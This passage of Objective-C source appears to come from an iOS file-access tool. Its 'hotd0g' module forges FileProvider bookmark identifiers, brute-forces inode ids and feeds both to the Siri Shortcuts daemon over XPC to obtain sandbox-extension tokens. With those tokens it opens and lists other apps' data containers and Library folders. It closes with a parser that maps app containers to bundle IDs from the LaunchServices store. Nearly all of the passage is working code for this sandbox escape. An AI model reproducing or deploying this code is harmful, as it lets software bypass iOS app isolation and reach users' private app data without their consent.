        NSString *identity = code == 4097 ? ail_hd_identity_check() : nil;
        NSString *hint = identity ? @"; the Siri Shortcuts service doesn't recognize this app's signature (see the line above)"
            : code == 4097 ? @"; the Siri Shortcuts service isn't answering (the signature names an installed app, so a restart is the next step)" : @"";
        NSString *detail = [NSString stringWithFormat:@"%@ [siri=%d dev=%d proto=%d sb=%d%@]",
                            error ?: @"VoiceShortcuts XPC failed", hasSiri ? 1 : 0, hasDev ? 1 : 0,
                            hasProto ? 1 : 0, mach, hint];
        ail_log(@"hotdog: VoiceShortcuts XPC %@", detail);
        // EPERM on 包名与图标' own folder (seen on iOS 15.8.8 after many grants)
        // or 4097, the connection cut off (iOS 16.5): either way the service
        // isn't working, and restarting the device restarts it.
        BOOL refused = ([error hasPrefix:@"NSPOSIXErrorDomain"] && code == EPERM) ||
                       ([error hasPrefix:@"NSCocoaErrorDomain"] && code == 4097);
        if (refused && !identity) ail_log(@"hotdog: the Siri Shortcuts service isn't working; restarting the device (or, jailbroken, killing siriactionsd) restarts it");
        ail_hd_set_status([@"connection failed: " stringByAppendingString:detail]);
        if (outError) *outError = detail;
        [lock lock];
        if (gHDConnectGeneration == generation) {
            gHDLastConnectFailure = CFAbsoluteTimeGetCurrent();
            gHDLastConnectDetail = detail;
            gHDConnected = NO;
            gHDServiceRefused = refused;
            gHDIdentityProblem = identity;
        }
        [lock unlock];
        return NO;
    }

    [lock lock];
    BOOL current = gHDConnectGeneration == generation;
    id replaced = nil;
    if (current) {
        if (gConnection != conn) replaced = gConnection;
        gConnection = conn;
        gProxy = proxy;
        gHDServiceRefused = NO;
        gHDIdentityProblem = nil;
        gHDConnected = YES;
        gHDLastConnectFailure = 0;
        gHDLastConnectDetail = nil;
    }
    [lock unlock];
    if (!current) {
        // hotd0g was reset while this probe ran (the Access Route changed):
        // its connection belongs to the old state.
        ail_hd_close_connection(conn);
        ail_log(@"hotdog: reset during the connection attempt; its connection was closed");
        if (outError) *outError = @"hotd0g was reset during the connection attempt";
        return NO;
    }
    // A connection left from before (gHDConnected was already NO) is closed
    // instead of staying open beside the new one.
    ail_hd_close_connection(replaced);
    ail_log(@"hotdog: connected to VoiceShortcuts");
    // Once, for comparison with Logs where the service cuts 包名与图标 off.
    static dispatch_once_t identityLogged;
    dispatch_once(&identityLogged, ^{ (void)ail_hd_identity_check(); });
    return YES;
}

// One synchronous resolveBookmarkData: round trip. Returns the scope token
// (the sandbox extension) and the path the daemon resolved to, or nil.
static BOOL ail_hd_resolve_bookmark(NSData *bm, NSString **outPath, NSData **outScope,
                                   NSTimeInterval timeout, NSString **outError)
{
    if (outPath) *outPath = nil;
    if (outScope) *outScope = nil;
    if (!bm.length) {
        if (outError) *outError = @"empty bookmark";
        return NO;
    }
    if (!ail_hd_connect(outError)) return NO;
    NSRecursiveLock *lock = ail_hd_lock();
    [lock lock];
    id<AILHDXPCConnection> connection = gConnection;
    [lock unlock];
    if (!connection) {
        if (outError) *outError = @"no VoiceShortcuts proxy";
        return NO;
    }
    __block NSData *scope = nil;
    __block NSString *path = nil;
    __block NSData *promiseScope = nil;
    __block NSData *originalScope = nil;
    __block NSError *resolveError = nil;
    __block NSString *kvcError = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    // A proxy of its own: NSXPC calls either the reply or the proxy's error
    // handler. The shared proxy's handler belonged to the connection probe,
    // so a service that died during this call was only noticed by timeout.
    __block NSError *connectionError = nil;
    id<AILHDVoiceShortcuts> proxy = [connection remoteObjectProxyWithErrorHandler:^(NSError *error) {
        connectionError = error;
        dispatch_semaphore_signal(sem);
    }];
    @try {
        [proxy resolveBookmarkData:ail_hd_outgoing_bookmark(bm, NO) completion:^(FPSandboxingURLWrapper *wrapper, NSData *__unused reply, NSError *error) {
            id w = (id)wrapper;
            if (w) {
                // Types are checked: the reply comes from another process.
                // The token and the path first, each optional key on its own:
                // iOS 15's wrapper has no promiseScope or original document,
                // and reading them in one statement threw away the token too
                // (every folder refused on iPadOS 15.8.8).
                @try {
                    id t = [w valueForKey:@"scope"];
                    if ([t isKindOfClass:NSData.class]) scope = t;
                    id u = [w valueForKey:@"url"];
                    if ([u isKindOfClass:NSURL.class]) path = [u path];
                } @catch (NSException *ex) {
                    kvcError = ex.reason;
                }
                @try {
                    id p = [w valueForKey:@"promiseScope"];
                    if ([p isKindOfClass:NSData.class]) promiseScope = p;
                } @catch (NSException *__unused ex) {}
                @try {
                    id o = [[w valueForKey:@"originalDocumentURLWrapper"] valueForKey:@"scope"];
                    if ([o isKindOfClass:NSData.class]) originalScope = o;
                } @catch (NSException *__unused ex) {}
            }
            if (error) resolveError = error;
            dispatch_semaphore_signal(sem);
        }];
    } @catch (NSException *ex) {
        if (outError) *outError = [NSString stringWithFormat:@"resolveBookmarkData raised: %@", ex.reason ?: ex.name];
        return NO;
    }
    BOOL timedOut = dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(timeout * NSEC_PER_SEC))) != 0;
    if (timedOut || connectionError) {
        // The service is gone or not answering. Without this, every folder
        // waited out the full timeout for each of its three attempts while
        // the route still counted as working. Drop the connection and let
        // the connect retry delay make the following grants fail at once.
        NSString *reason = timedOut ? [NSString stringWithFormat:@"no reply within %.0f s", timeout]
            : [NSString stringWithFormat:@"%@ %ld", connectionError.domain, (long)connectionError.code];
        ail_log(@"hotdog: resolveBookmarkData failed (%@); dropping the connection", reason);
        [lock lock];
        // Only the connection in use says something about the route. One
        // that a reset or a newer connection has replaced fails here because
        // it was closed: stamping that as a fresh failure made the new
        // connection count as lost, and every grant fail for the retry delay.
        BOOL current = (id)gConnection == (id)connection;
        if (current) {
            gProxy = nil;
            gConnection = nil;
            gHDConnected = NO;
            gHDLastConnectFailure = CFAbsoluteTimeGetCurrent();
            gHDLastConnectDetail = [@"connection lost: " stringByAppendingString:reason];
            // 4097: the connection was cut off, i.e. the service isn't running.
            // A timeout alone doesn't say that; the next connection test decides.
            if ([connectionError.domain isEqualToString:NSCocoaErrorDomain] && connectionError.code == 4097)
                gHDServiceRefused = YES;
        }
        [lock unlock];
        [connection invalidate];
        if (current) ail_hd_set_status([@"connection lost: " stringByAppendingString:reason]);
        if (outError) *outError = timedOut ? @"resolveBookmarkData got no reply" : reason;
        return NO;
    }
    // The wrapper can carry two more extensions (a promised file, the original
    // document); consume them so the grant is complete.
    if (promiseScope.length) ail_hd_hold_extra(ail_hd_consume_scope(promiseScope), @"promised file");
    if (originalScope.length) ail_hd_hold_extra(ail_hd_consume_scope(originalScope), @"original document");
    if (!scope.length) {
        NSString *reason = kvcError.length ? kvcError
            : resolveError ? [NSString stringWithFormat:@"%@ %ld", resolveError.domain, (long)resolveError.code]
                           : @"no scope token in reply";
        if (outError) *outError = reason;
        return NO;
    }
    if (outPath) *outPath = path;
    if (outScope) *outScope = scope;
    return YES;
}

// Forge "fp:/<blob>/<provider>/<domain>/<item>", resolve it and consume the
// token. Returns the handle (>= 0) and the resolved path, or a negative code.
static int64_t ail_hd_resolve_item(NSString *provider, NSString *domain, NSString *item, NSString **outPath)
{
    if (outPath) *outPath = nil;
    NSData *carrier = nil;
    NSString *blob = nil;
    if (!ail_hd_carrier(&carrier, &blob)) return -4;
    NSString *fpid = [NSString stringWithFormat:@"fp:/%@/%@/%@/%@", blob, provider, domain ?: @"", item];
    NSData *forged = ail_bm_rebuild(carrier, 0x2070, [fpid dataUsingEncoding:NSUTF8StringEncoding], 0x0101);
    if (!forged) return -4;
    NSString *resolved = nil;
    NSData *scope = nil;
    if (!ail_hd_resolve_bookmark(forged, &resolved, &scope, 8.0, NULL)) return -4;
    int64_t handle = ail_hd_consume_scope(scope);
    if (handle < 0) return -5;
    if (outPath) *outPath = resolved;
    return handle;
}

static NSMutableDictionary<NSString *, NSNumber *> *gHDKnownInodes;

// LocalStorage resolves fid=<inode>. The inode comes from lstat when the
// path's metadata is readable; otherwise walk down from the data-volume home,
// granting each directory so the next component can be listed.
static unsigned long long ail_hd_inode(NSString *path)
{
    struct stat st;
    if (lstat(path.fileSystemRepresentation, &st) == 0 && st.st_ino) return st.st_ino;

    NSRecursiveLock *lock = ail_hd_lock();
    [lock lock];
    if (!gHDKnownInodes) gHDKnownInodes = [NSMutableDictionary new];
    NSNumber *known = gHDKnownInodes[path];
    [lock unlock];
    if (known.unsignedLongLongValue) return known.unsignedLongLongValue;

    unsigned long long curIno = 0;
    NSString *curPath = nil;
    // The boot-root search below probes up to 512 inode ids, each an XPC round
    // trip. If the Shortcuts daemon answers slowly, that can run for minutes
    // and the UI appears hung. Stop after a wall-clock budget: a slow daemon
    // then fails fast and the caller falls back (worse_query, or the picker).
    CFAbsoluteTime inodeDeadline = CFAbsoluteTimeGetCurrent() + 8.0;
    for (NSString *boot in @[@"/private/var/mobile", @"/private/var"]) {
        if (!ail_hd_under(path, boot)) continue;
        NSNumber *rootKnown = nil;
        [lock lock];
        rootKnown = gHDKnownInodes[boot];
        [lock unlock];
        if (rootKnown.unsignedLongLongValue) {
            curIno = rootKnown.unsignedLongLongValue;
            curPath = boot;
            break;
        }
        struct stat bootStat;
        if (lstat(boot.fileSystemRepresentation, &bootStat) == 0 && bootStat.st_ino) {
            curIno = bootStat.st_ino;
            curPath = boot;
            [lock lock];
            gHDKnownInodes[boot] = @(bootStat.st_ino);
            [lock unlock];
            break;
        }
        for (unsigned long long i = 1; i <= 512; i++) {
            if (CFAbsoluteTimeGetCurrent() > inodeDeadline) {
                ail_log(@"hotdog: inode search for %@ gave up after the time budget (daemon too slow)", boot);
                break;
            }
            NSString *resolved = nil;
            int64_t handle = ail_hd_resolve_item(kLocalStorageProvider, @"",
                                                [NSString stringWithFormat:@"fid=%llu", i], &resolved);
            if (handle < 0) continue;
            BOOL match = [ail_hd_norm(resolved ?: @"") isEqualToString:boot];
            ail_hd_release(handle);
            if (match) {
                curIno = i;
                curPath = boot;
                [lock lock];
                gHDKnownInodes[boot] = @(i);
                [lock unlock];
                break;
            }
        }
        if (curPath) break;
    }
    if (!curPath) return 0;

    NSUInteger start = curPath.pathComponents.count;
    NSArray<NSString *> *comps = path.pathComponents;
    for (NSUInteger i = start; i < comps.count; i++) {
        NSString *want = comps[i];
        NSString *nextPath = [curPath stringByAppendingPathComponent:want];
        [lock lock];
        NSNumber *step = gHDKnownInodes[nextPath];
        [lock unlock];
        if (step.unsignedLongLongValue) {
            curIno = step.unsignedLongLongValue;
            curPath = nextPath;
            continue;
        }
        struct stat child;
        if (lstat(nextPath.fileSystemRepresentation, &child) == 0 && child.st_ino) {
            curIno = child.st_ino;
            curPath = nextPath;
            [lock lock];
            gHDKnownInodes[curPath] = @(curIno);
            [lock unlock];
            continue;
        }
        NSString *ignored = nil;
        int64_t parent = ail_hd_resolve_item(kLocalStorageProvider, @"",
                                            [NSString stringWithFormat:@"fid=%llu", curIno], &ignored);
        if (parent < 0) return 0;
        DIR *d = opendir(curPath.fileSystemRepresentation);
        if (!d) { ail_hd_release(parent); return 0; }
        unsigned long long next = 0;
        struct dirent *e;
        while ((e = readdir(d))) {
            if (!strcmp(e->d_name, want.fileSystemRepresentation)) { next = e->d_ino; break; }
        }
        closedir(d);
        ail_hd_release(parent);
        if (!next) return 0;
        curIno = next;
        curPath = nextPath;
        [lock lock];
        gHDKnownInodes[curPath] = @(curIno);
        [lock unlock];
    }
    return curIno;
}

static int64_t ail_hd_try_photos(NSString *canonical, NSString **outError)
{
    NSString *item = ail_hd_photos_item(canonical);
    if (!item) {
        if (outError) *outError = @"not a Pictures/Containers path";
        return -1;
    }
    int64_t handle = ail_hd_resolve_item(kPhotosProvider, @"", item, NULL);
    if (handle < 0) {
        if (outError) *outError = @"PhotosFileProvider refused";
        return handle;
    }
    if (!ail_hd_openable(canonical)) {
        if (outError) *outError = @"token didn't open the path";
        ail_hd_release(handle);
        return -5;
    }
    return handle;
}

static int64_t ail_hd_try_fid(NSString *canonical, NSString **outError)
{
    if (!ail_hotdog_supports(canonical)) {
        if (outError) *outError = @"unsupported path";
        return -1;
    }
    unsigned long long ino = ail_hd_inode(canonical);
    if (!ino) {
        if (outError) *outError = @"inode unknown";
        return -3;
    }
    int64_t handle = ail_hd_resolve_item(kLocalStorageProvider, @"",
                                        [NSString stringWithFormat:@"fid=%llu", ino], NULL);
    if (handle < 0) {
        if (outError) *outError = [NSString stringWithFormat:@"LocalStorage fid=%llu refused", ino];
        return handle;
    }
    if (!ail_hd_openable(canonical)) {
        if (outError) *outError = [NSString stringWithFormat:@"fid=%llu token didn't open the path", ino];
        ail_hd_release(handle);
        // The remembered number may belong to a folder that was since
        // removed and made again: forget it, so the next try looks it up
        // instead of failing the same way until the app is restarted.
        NSRecursiveLock *lock = ail_hd_lock();
        [lock lock];
        [gHDKnownInodes removeObjectForKey:canonical];
        [lock unlock];
        return -5;
    }
    return handle;
}

// The daemon can resolve a plain bookmark of a path it can reach even when we
// cannot make a FileProvider identifier for it. On iOS 15-17 this needs no
// carrier at all; from iOS 18 it is refused for the container paths.
static int64_t ail_hd_try_plain(NSString *canonical, NSString **outError)
{
    NSData *bm = nil;
    NSError *e = nil;
    if (!ail_hd_bookmark_for(canonical, &bm, &e) || !bm.length) {
        if (outError) *outError = [NSString stringWithFormat:@"bookmark failed (%@ %ld)", e.domain, (long)e.code];
        return -4;
    }
    NSData *scope = nil;
    NSString *path = nil;
    if (!ail_hd_resolve_bookmark(bm, &path, &scope, 8.0, outError)) return -4;
    int64_t handle = ail_hd_consume_scope(scope);
    if (handle < 0) {
        if (outError) *outError = @"token could not be consumed";
        return -5;
    }
    if (!ail_hd_openable(canonical)) {
        if (outError) *outError = @"plain bookmark token didn't open the path";
        ail_hd_release(handle);
        return -5;
    }
    return handle;
}

NSString *ail_hotdog_identity_problem(void)
{
    NSRecursiveLock *lock = ail_hd_lock();
    [lock lock];
    NSString *problem = gHDIdentityProblem;
    [lock unlock];
    return problem;
}

BOOL ail_hotdog_service_refused(void)
{
    NSRecursiveLock *lock = ail_hd_lock();
    [lock lock];
    BOOL refused = gHDServiceRefused;
    [lock unlock];
    return refused;
}

AILHotdogServiceState ail_hotdog_probe_service(NSTimeInterval *seconds, NSString **detail)
{
    if (seconds) *seconds = 0;
    if (detail) *detail = nil;
    ail_hd_load_frameworks();
    NSData *selfBM = nil;
    if (!ail_hd_bookmark_for(NSTemporaryDirectory() ?: NSHomeDirectory(), &selfBM, NULL) || !selfBM.length) {
        if (detail) *detail = @"could not bookmark the app's own folder";
        return AILHotdogServiceUnknown;
    }
    CFAbsoluteTime start = CFAbsoluteTimeGetCurrent();
    id connection = nil;
    NSString *error = nil;
    NSInteger code = 0;
    // A connection of its own, closed again: the one grants use is untouched.
    BOOL ok = ail_hd_probe_connection(NO, selfBM, &connection, NULL, &error, &code);
    // Not after a timeout: a second three-second wait says nothing new.
    if (!ok && code != -1001) ok = ail_hd_probe_connection(YES, selfBM, &connection, NULL, &error, &code);
    if (seconds) *seconds = CFAbsoluteTimeGetCurrent() - start;
    if (ok) {
        [(id<AILHDXPCConnection>)connection invalidate];
        return AILHotdogServiceAnswering;
    }
    if (detail) *detail = error;
    if (code == -1001) return AILHotdogServiceNotAnswering;
    if ([error hasPrefix:@"NSCocoaErrorDomain"] && (code == 4097 || code == 4099)) return AILHotdogServiceNotRunning;
    if ([error hasPrefix:@"NSPOSIXErrorDomain"] && code == EPERM) return AILHotdogServiceRefusing;
    return AILHotdogServiceUnknown;
}

BOOL ail_hotdog_plain_bookmark_available(void)
{
    return AILHotdogPlainBookmarkAvailableForVersion(NSProcessInfo.processInfo.operatingSystemVersion.majorVersion);
}

BOOL ail_hotdog_available(void)
{
    NSRecursiveLock *lock = ail_hd_lock();
    [lock lock];
    BOOL connected = gHDConnected;
    [lock unlock];
    if (connected) return YES;
    NSString *error = nil;
    BOOL ok = ail_hd_connect(&error);
    return ok;
}

int64_t ail_hotdog_token(NSString *path)
{
    NSString *canonical = ail_hd_norm(path);
    if (!ail_hotdog_supports(canonical)) return -1;
    if (ail_hd_path_recently_failed(canonical)) return -4;

    int64_t handle = -1;
    NSString *photosError = nil, *fidError = nil, *plainError = nil;
    if (!ail_hd_connect(NULL)) {
        ail_hd_note_failure(canonical);
        return -2;
    }
    // The forged routes (Photos "../", LocalStorage fid=) need a carrier. The
    // plain bookmark doesn't: on iOS 15/16/17 the daemon resolves it with no
    // carrier at all, so it is always tried. Without a carrier, skip the
    // forged routes instead of failing each one per folder (a device log on
    // iOS 27.0.1 showed 1,154 such failures with Prefer hotd0g).
    BOOL carrier = ail_hd_carrier(NULL, NULL);
    if (carrier) {
        handle = ail_hd_try_photos(canonical, &photosError);
        if (handle < 0) handle = ail_hd_try_fid(canonical, &fidError);
    } else {
        photosError = fidError = @"no carrier";
    }
    if (handle < 0) handle = ail_hd_try_plain(canonical, &plainError);
    // iOS 27.2 refuses the grant for some folders in Library (Caches,
    // Preferences) while the grant for Library itself still covers them: on
    // 27.2.1 both list, and their files open for writing except a few iOS
    // blocks one by one (com.apple.springboard.plist). The caller checks the
    // handle really opens the target (wq_grant_opens), so a Library grant that
    // doesn't reach it is released again.
    if (handle < 0 && carrier && ail_hd_under(canonical, kLibraryRoot) && ![canonical isEqualToString:kLibraryRoot]) {
        NSString *libraryError = nil;
        handle = ail_hd_try_photos(kLibraryRoot, &libraryError);
        if (handle < 0) handle = ail_hd_try_fid(kLibraryRoot, &libraryError);
        static dispatch_once_t announced;
        if (handle >= 0) dispatch_once(&announced, ^{
            ail_log(@"hotdog: %@ refused its own grant; using the grant for Library instead", canonical);
        });
    }

    if (handle >= 0) {
        ail_hd_set_status([NSString stringWithFormat:@"active (%@)", canonical.lastPathComponent ?: canonical]);
        // A resolved-path mismatch is not fatal (the token can cover the
        // parent); the openable check above is what decides.
        // One line per folder buried the rest of the Log (1,430 of 1,462
        // lines on an iPad listing): log the first grant, then a count.
        static NSUInteger granted;
        NSRecursiveLock *lock = ail_hd_lock();
        [lock lock];
        NSUInteger count = ++granted;
        [lock unlock];
        NSString *route = carrier ? @"" : @" (plain bookmark, no carrier)";
        if (count == 1) ail_log(@"hotdog: granted %@%@", canonical, route);
        else if (count % 500 == 0) ail_log(@"hotdog: %lu folders granted (latest %@%@)", (unsigned long)count, canonical, route);
        return handle;
    }
    ail_hd_note_failure(canonical);
    NSString *detail = [NSString stringWithFormat:@"grant failed for %@ (photos=%@, fid=%@, plain=%@)",
                        canonical, photosError ?: @"skip", fidError ?: @"skip", plainError ?: @"skip"];
    if (!carrier) {
        // The same failure for every folder: log the first and then a count.
        static NSUInteger failedWithoutCarrier;
        NSRecursiveLock *lock = ail_hd_lock();
        [lock lock];
        NSUInteger count = ++failedWithoutCarrier;
        [lock unlock];
        ail_hd_set_status(AILLocalized(@"no FileProvider carrier, and the plain bookmark route is refused on this iOS version"));
        if (count == 1) ail_log(@"hotdog: %@", detail);
        else if (count % 500 == 0) ail_log(@"hotdog: %lu grants failed without a carrier (latest %@)", (unsigned long)count, canonical);
        return -4;
    }
    ail_hd_set_status(detail);
    ail_log(@"hotdog: %@", detail);
    return handle < 0 ? handle : -4;
}

NSArray<NSString *> *ail_hotdog_list_dir(NSString *path)
{
    NSString *canonical = ail_hd_norm(path);
    if (!ail_hotdog_supports(canonical)) return nil;
    int64_t handle = -1;
    DIR *dir = opendir(canonical.fileSystemRepresentation);
    if (!dir) {
        handle = ail_hotdog_token(canonical);
        if (handle < 0) return nil;
        dir = opendir(canonical.fileSystemRepresentation);
        if (!dir) { ail_hd_release(handle); return nil; }
    }
    NSUInteger skipped = 0;
    int readError = 0;
    NSArray<NSString *> *names = ail_hd_read_names(dir, &skipped, &readError);
    closedir(dir);
    if (handle >= 0) ail_hd_release(handle);
    if (skipped) ail_log(@"hotdog: %lu name(s) in %@ aren't valid UTF-8 and are not listed", (unsigned long)skipped, canonical);
    if (readError) {
        // A partial listing would look complete: report it as failed.
        ail_log(@"hotdog: listing %@ stopped: %s", canonical, strerror(readError));
        return nil;
    }
    return ail_hd_child_paths(canonical, names);
}

AILHotdogCheckResult ail_hotdog_check(NSUInteger *count)
{
    if (count) *count = 0;
    NSString *path = [kContainersRoot stringByAppendingPathComponent:@"Data/Application"];
    ail_hd_clear_failures();
    int64_t handle = ail_hotdog_token(path);
    if (handle < 0) return handle == -2 ? AILHotdogCheckNoConnection : AILHotdogCheckNoAccess;
    NSArray<NSString *> *apps = ail_hotdog_list_dir(path);   // opens under the grant just made
    ail_hd_release(handle);
    if (count) *count = apps.count;
    return apps ? AILHotdogCheckWorks : AILHotdogCheckNoAccess;
}


#endif

#pragma mark - LaunchServices store (csstore) parsing
//
// Adapted in simplified form from kolbicz/WQFiles WQLaunchServices.m
// (GPL-3.0): record layout table, string decoding and container claiming
// follow upstream; plugin/extension records and automatic layout inference
// are omitted. Only app container -> bundle ID and bundle ID -> name are
// extracted.

#import <sys/xattr.h>

typedef struct {
    const char *label;
    uint32_t bundleSize, bundleID, container, name, displayName, bundlePath;
} AILLSLayout;
static const AILLSLayout kAILLSLayouts[] = {
    { "27.0",  0x250, 0x0c, 0x68, 0x6c, 0x74, 0x00 },
    { "27.2",  0x25c, 0x0c, 0x6c, 0x70, 0x78, 0x00 },
    { "27.2b", 0x25c, 0x10, 0x6c, 0x70, 0x78, 0x00 },
    { "27.3s", 0x260, 0x0c, 0x6c, 0x70, 0x78, 0x00 },
    { "26",    0x23c, 0x0c, 0x64, 0x68, 0x70, 0x00 },
    { "26.5",  0x23c, 0x0c, 0x60, 0x64, 0x6c, 0x00 },
    { "18.5",  0x230, 0x0c, 0x60, 0x6c, 0x6c, 0x00 },
    { "17.3",  0x228, 0x0c, 0x60, 0x6c, 0x6c, 0x00 },
};
static const size_t kAILLSLayoutCount = sizeof(kAILLSLayouts) / sizeof(kAILLSLayouts[0]);
static const uint32_t kAILLSMaxStringID = 1 << 20;
static const size_t kAILLSMaxRecordSize = 0x260;

static uint32_t ail_rd32(const uint8_t *p) { uint32_t v; memcpy(&v, p, 4); return v; }

static NSString *ail_cs_string(const uint8_t *b, size_t n, size_t o)
{
    if (o > n || n - o < 8) return nil;
    uint32_t len = ail_rd32(b + o + 4);
    if (len == 0 || len >= 0x800 || len >= n - o - 8 || (len % 4 && b[o + 8 + len] != 0)) return nil;
    if (memchr(b + o + 8, 0, len)) return nil;
    return [[NSString alloc] initWithBytes:b + o + 8 length:len encoding:NSUTF8StringEncoding];
}

static BOOL ail_looks_like_bundle_id(NSString *s)
{
    static NSCharacterSet *bad;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        bad = [[NSCharacterSet characterSetWithCharactersInString:
                @"abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789.-_"] invertedSet];
    });
    return s.length > 2 && [s containsString:@"."] && ![s hasPrefix:@"."]
        && [s rangeOfCharacterFromSet:bad].location == NSNotFound;
}

static NSString *ail_ls_clean_path(NSString *path)
{
    if (![path isKindOfClass:NSString.class]) return nil;
    NSString *p = path;
    while (p.length > 1 && [p hasSuffix:@"/"]) p = [p substringToIndex:p.length - 1];
    if ([p hasPrefix:@"/var/"]) p = [@"/private" stringByAppendingString:p];
    return p;
}

static BOOL ail_is_app_container_path(NSString *path)
{
    static NSString *prefix = @"/private/var/mobile/Containers/Data/Application/";
    if (![path hasPrefix:prefix] || path.length != prefix.length + 36) return NO;
    return [[NSUUID alloc] initWithUUIDString:[path substringFromIndex:prefix.length]] != nil;
}

/// Parse a csstore. On success returns YES and fills container->bundleID and
/// bundleID->displayName dictionaries for the best-matching known layout.
static BOOL ail_parse_ls_store(NSData *data, NSDictionary **containersOut, NSDictionary **namesOut)
{
    const uint8_t *b = data.bytes;
    size_t n = data.length;
    if (n < 4096 || !b || memcmp(b, "bdsl", 4) != 0) {
        ail_log(@"lsstore: not a LaunchServices store (size %zu)", n);
        return NO;
    }
    NSRange heapRange = [data rangeOfData:[NSData dataWithBytes:"<string>" length:8]
                                  options:0 range:NSMakeRange(0, n)];
    size_t heap = heapRange.location == NSNotFound ? 0 : heapRange.location;

    const uint32_t kIDs = kAILLSMaxStringID;
    uint8_t *need = calloc(kIDs / 8, 1), *inHeap = calloc(kIDs / 8, 1);
    if (!need || !inHeap) { free(need); free(inHeap); return NO; }
    NSMutableArray<NSMutableData *> *layoutRecs = [NSMutableArray new];
    for (size_t l = 0; l < kAILLSLayoutCount; l++) [layoutRecs addObject:[NSMutableData new]];

    for (size_t o = 0; o + 8 + kAILLSMaxRecordSize <= n; o += 4) {
        uint32_t size = ail_rd32(b + o + 4);
        const uint8_t *u = b + o + 8;
        for (size_t l = 0; l < kAILLSLayoutCount; l++) {
            const AILLSLayout *L = &kAILLSLayouts[l];
            if (size != L->bundleSize) continue;
            uint32_t r[5] = { ail_rd32(u + L->bundleID), ail_rd32(u + L->name),
                              ail_rd32(u + L->displayName), ail_rd32(u + L->container),
                              ail_rd32(u + L->bundlePath) };
            if (!r[0] || (r[0] & 3) || (r[0] >> 2) >= kIDs) continue;
            if (layoutRecs[l].length / (5 * sizeof(uint32_t)) >= 20000) continue;
            [layoutRecs[l] appendBytes:r length:sizeof(r)];
            for (int i = 0; i < 5; i++) {
                if (r[i] && !(r[i] & 3) && (r[i] >> 2) < kIDs)
                    need[(r[i] >> 2) / 8] |= 1 << ((r[i] >> 2) % 8);
            }
        }
    }

    NSMutableDictionary<NSNumber *, NSString *> *strings = [NSMutableDictionary new];
    NSMutableDictionary<NSNumber *, id> *pathStrings = [NSMutableDictionary new];
    NSMutableDictionary<NSNumber *, id> *appPathStrings = [NSMutableDictionary new];
    for (size_t o = 0; o + 8 <= n; o += 4) {
        uint32_t sid = ail_rd32(b + o);
        if (!sid || sid >= kIDs || !(need[sid / 8] & (1 << (sid % 8)))) continue;
        BOOL here = o >= heap, had = strings[@(sid)] != nil;
        BOOL keepGeneral = !had || (here && !(inHeap[sid / 8] & (1 << (sid % 8))));
        uint32_t peekLen = ail_rd32(b + o + 4);
        BOOL maybePath = peekLen >= 6 && peekLen < 0x400 && b[o + 8] == '/';
        if (!keepGeneral && !maybePath) continue;
        NSString *s = ail_cs_string(b, n, o);
        if (!s) continue;
        if (maybePath) {
            NSMutableDictionary *table = [s containsString:@"/mobile/Containers/Data/"] ? pathStrings
                : ([s hasSuffix:@".app"] || [s hasSuffix:@".app/"]) ? appPathStrings : nil;
            id previous = table[@(sid)];
            if (table && !previous) table[@(sid)] = s;
            else if (table && ![previous isEqual:s]) table[@(sid)] = NSNull.null;
        }
        if (!keepGeneral) continue;
        if (!had && strings.count >= 60000) break;
        strings[@(sid)] = s;
        if (here) inHeap[sid / 8] |= 1 << (sid % 8);
    }
    free(need);
    free(inHeap);

    NSDictionary *bestContainers = nil, *bestNames = nil;
    const char *bestLabel = "none";
    for (size_t l = 0; l < kAILLSLayoutCount; l++) {
        NSMutableDictionary<NSString *, id> *containers = [NSMutableDictionary new];
        NSMutableDictionary<NSString *, NSString *> *names = [NSMutableDictionary new];
        NSData *recs = layoutRecs[l];
        const uint32_t *r = recs.bytes;
        for (NSUInteger i = 0; i < recs.length / sizeof(uint32_t); i += 5) {
            NSString *bid = strings[@(r[i] >> 2)];
            if (!ail_looks_like_bundle_id(bid)) continue;
            NSString *container = nil;
            if (r[i + 3] && !(r[i + 3] & 3)) {
                id p = pathStrings[@(r[i + 3] >> 2)];
                if (p != NSNull.null) container = p ?: strings[@(r[i + 3] >> 2)];
            }
            NSString *clean = ail_ls_clean_path(container);
            BOOL appRecord = clean && ail_is_app_container_path(clean);
            if (!appRecord && r[i + 4] && !(r[i + 4] & 3)) {
                id appPath = appPathStrings[@(r[i + 4] >> 2)];
                if ([appPath isKindOfClass:NSString.class]) appRecord = YES;
            }
            if (appRecord && clean && ail_is_app_container_path(clean)) {
                id known = containers[clean];
                if (!known) containers[clean] = bid;
                else if (![known isEqual:bid]) containers[clean] = NSNull.null;
            }
            if (appRecord) {
                NSString *display = (r[i + 2] & 3) ? nil : strings[@(r[i + 2] >> 2)];
                NSString *name = (r[i + 1] & 3) ? nil : strings[@(r[i + 1] >> 2)];
                // A poor value (the bundle ID itself, a path) must not claim
                // the slot: another record for the same id may carry the
                // real display name. Prefer display, fall back to name.
                NSString *chosen = nil;
                for (NSString *candidate in @[display ?: @"", name ?: @""]) {
                    if (candidate.length && ![candidate isEqualToString:bid] &&
                        ![candidate hasPrefix:@"/"] && ![candidate containsString:@".app/"]) {
                        chosen = candidate;
                        break;
                    }
                }
                if (chosen && !names[bid]) names[bid] = chosen;
            }
        }
        for (NSString *path in containers.allKeys)
            if (containers[path] == NSNull.null) [containers removeObjectForKey:path];
        if (!bestContainers || containers.count > bestContainers.count ||
            (containers.count == bestContainers.count && names.count > bestNames.count)) {
            bestContainers = containers;
            bestNames = names;
            bestLabel = kAILLSLayouts[l].label;
        }
    }
    ail_log(@"lsstore: layout %s mapped %lu containers, %lu names",
            bestLabel, (unsigned long)bestContainers.count, (unsigned long)bestNames.count);
    // Sample a few resolved names so the diagnostics page proves whether
    // the name fields of the chosen layout are actually being read.
    NSMutableArray<NSString *> *samples = [NSMutableArray new];
    for (NSString *bid in bestNames) {
        if (samples.count >= 3) break;
        [samples addObject:[NSString stringWithFormat:@"%@ = %@", bid, bestNames[bid]]];
    }
    if (samples.count) {
        ail_log(@"lsstore: name samples: %@", [samples componentsJoinedByString:@", "]);
    }
    if (bestContainers.count < 5) return NO;
    if (containersOut) *containersOut = bestContainers;
    if (namesOut) *namesOut = bestNames;
    return YES;
}

/// Find and read the newest LaunchServices csstore under InternalDaemon.
/// Only the store file is read; no app data contents are touched.
static NSData *ail_read_ls_store(void)
{
    // Remembered location first: rescanning every daemon container on each
    // refresh is slow and hammers the Shortcuts service with grants.
